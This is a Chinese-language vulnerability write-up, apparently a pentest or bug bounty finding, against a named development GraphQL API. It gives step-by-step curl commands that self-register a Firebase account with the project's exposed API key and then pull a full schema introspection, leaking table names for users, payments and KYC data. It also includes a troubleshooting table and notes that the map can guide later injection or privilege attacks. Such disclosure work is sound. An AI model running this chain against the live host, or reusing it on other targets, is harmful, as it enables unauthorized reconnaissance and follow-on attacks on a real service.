# Mobingo dev PostGraphile GraphQL：自注册 Firebase 账号 → 全量 introspection

## 原理 / 前提
- 后端为 **PostGraphile**（把 PostgreSQL schema 自动映射成 GraphQL），端点 `POST /graphql`。
- 鉴权层只验 **Firebase ID token 有效性**，**不要求**该 Firebase 用户在后端库中有 staff/业务记录。
- 对应 Firebase 项目（mobingo-dev）**开放 email/password 自助注册**，且 **未强制 App Check**。
- PostGraphile 默认未关闭 introspection。
=> 任意人可零成本铸造"合法 token"过鉴权层，随后拉回整份数据库结构地图。
- 数据面由 PostGraphile 行级权限（RLS）拦截，返回 `Not Authorised!`，未读到真实数据 → 定级 low。

## 步骤 0：基线（证明端点要 token，排除完全匿名）
```bash
curl -sS --noproxy '*' -X POST https://api.dev.mobingo.wildrubygames.com/graphql \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ __typename }"}'
# 判据：401 {"message":"invalid access token"}
```

## 步骤 1：自助注册铸 ID token
Firebase web apiKey 一般来自前端 bundle / `firebase-config.json`；本例为 mobingo-dev 项目：
`AIzaSyCaoWqLWm7urKHYUy_GSU55mXglWBxbIFs`
```bash
KEY=AIzaSyCaoWqLWm7urKHYUy_GSU55mXglWBxbIFs
curl -sS -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<一次性邮箱>@example.com","password":"<REDACTED>","returnSecureToken":true}'
# 判据：200 JSON 含 idToken / localId
```
要点：
- 带 `X-Firebase-AppCheck: garbage` 仍返回 200 → **App Check 未强制**，无需真实 App Check token。
- 同一邮箱重复 signUp 会 `EMAIL_EXISTS`，换一个一次性邮箱即可。

## 步骤 2：带 token 过鉴权层 + 拉 introspection
```bash
IDT='<上一步 idToken>'
UID='<上一步 localId>'
curl -sS --noproxy '*' -X POST https://api.dev.mobingo.wildrubygames.com/graphql \
  -H "Authorization: Bearer $IDT" \
  -H "X-User-ID: $UID" \
  -H 'X-Version-ID: v1.0.270' \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ __schema { queryType { name fields { name } } mutationType { name fields { name } } } }"}' \
  -o gql_introspection.json -w '%{http_code} %{size_download}\n'
# 实测：200 54656（字节），Query/Mutation 顶层字段名全量返回
```
实测泄露的顶层 Query（部分）：
`allUsers`、`allPayments`、`allCashOuts`、`allBets`、`allRoles`、`allRoleAssignments`、
`allKycVerifications`、`allIdPhotoVerifications` …
即 User / Payment / CashOut / Bet / Role / RoleAssignment / KYC / IdPhotoVerification 等全部表与字段、Mutation 清单均可枚举。
需要完整类型定义时，用标准 IntrospectionQuery（get-graphql-schema / graphql-core）再打一遍即可。

## 步骤 3：数据面判据（决定定级）
```bash
curl -sS --noproxy '*' -X POST https://api.dev.mobingo.wildrubygames.com/graphql \
  -H "Authorization: Bearer $IDT" -H "X-User-ID: $UID" \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ allUsers(first:3) { totalCount nodes { userId email } } }"}'
# 实测：200 {"errors":[{"message":"Not Authorised!"}],"data":{"allUsers":null}}
```
→ RLS 生效，未读到真实玩家数据；仅 schema 泄露，按 low。
若某查询未报错并返回数据，则按数据敏感度立即上调严重度。

## 步骤 4：证明「无需后端 staff 记录」（差异点佐证）
同 token 打 REST 登录：
```bash
curl -sS --noproxy '*' -X POST https://api.dev.mobingo.wildrubygames.com/login \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' -d '{}'
# 实测：404 cannot login user —— 说明业务库里没有该用户，却仍能通过 GraphQL 鉴权层
```

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 401 `invalid access token` | 未带 token / idToken 过期（默认 1h，用 refreshToken 到 securetoken.googleapis.com/v1/token 续） |
| 400 `ADMIN_ONLY_OPERATION` | 该 Firebase 项目关闭了自助注册，整条链断 |
| 报 `introspection is not allowed` | 服务端关闭了 introspection |
| 200 但 `__schema` 为空 / 只有 `__typename` | 被中间件或插件裁剪 schema |
| 403 / Cloudflare 页 | 走错边缘或本机代理污染，用 `--noproxy '*'` / `requests(trust_env=False)` 直连 |

## 影响
- 泄露 100+ Query 与全部表/字段/Mutation 名称，等于拿到精确数据库结构地图，可直接指导后续越权/注入/批量赋值攻击的字段定位。
- 鉴权门槛可被零成本自注册账号满足（无需邀请、无需真实人员身份）。
- 本次未读到真实数据（RLS 生效），故为 low；schema 泄露本身仍是有效信息面。
